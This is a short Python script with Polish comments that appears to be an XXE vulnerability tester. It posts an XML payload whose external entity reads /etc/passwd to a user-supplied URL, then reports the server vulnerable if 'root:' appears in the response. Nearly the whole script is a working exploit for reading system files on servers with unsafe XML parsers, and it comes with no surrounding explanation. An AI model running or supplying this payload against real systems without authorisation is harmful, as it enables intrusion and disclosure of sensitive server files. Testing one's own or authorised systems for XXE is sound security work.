import requests

def test_xxe(url):
    headers = {'Content-Type': 'application/xml'}

    # Payload XML z definicją zewnętrznej encji do pliku /etc/passwd
    xml_payload = """<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [
    <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
    <foo>&xxe;</foo>"""

    print(f"[*] Wysyłam payload XXE do {url}...")

    try:
        response = requests.post(url, data=xml_payload, headers=headers, timeout=10)
        if response.status_code == 200 and "root:" in response.text:
            print("[+] Serwer jest podatny na XXE! W odpowiedzi znaleziono zawartość /etc/passwd")
        else:
            print("[-] Serwer prawdopodobnie nie jest podatny na XXE.")
    except Exception as e:
        print(f"[!] Błąd podczas testu: {e}")

if __name__ == "__main__":
    target_url = input("Podaj URL endpointu akceptującego XML (np. http://example.com/api/xml): ").strip()
    test_xxe(target_url)
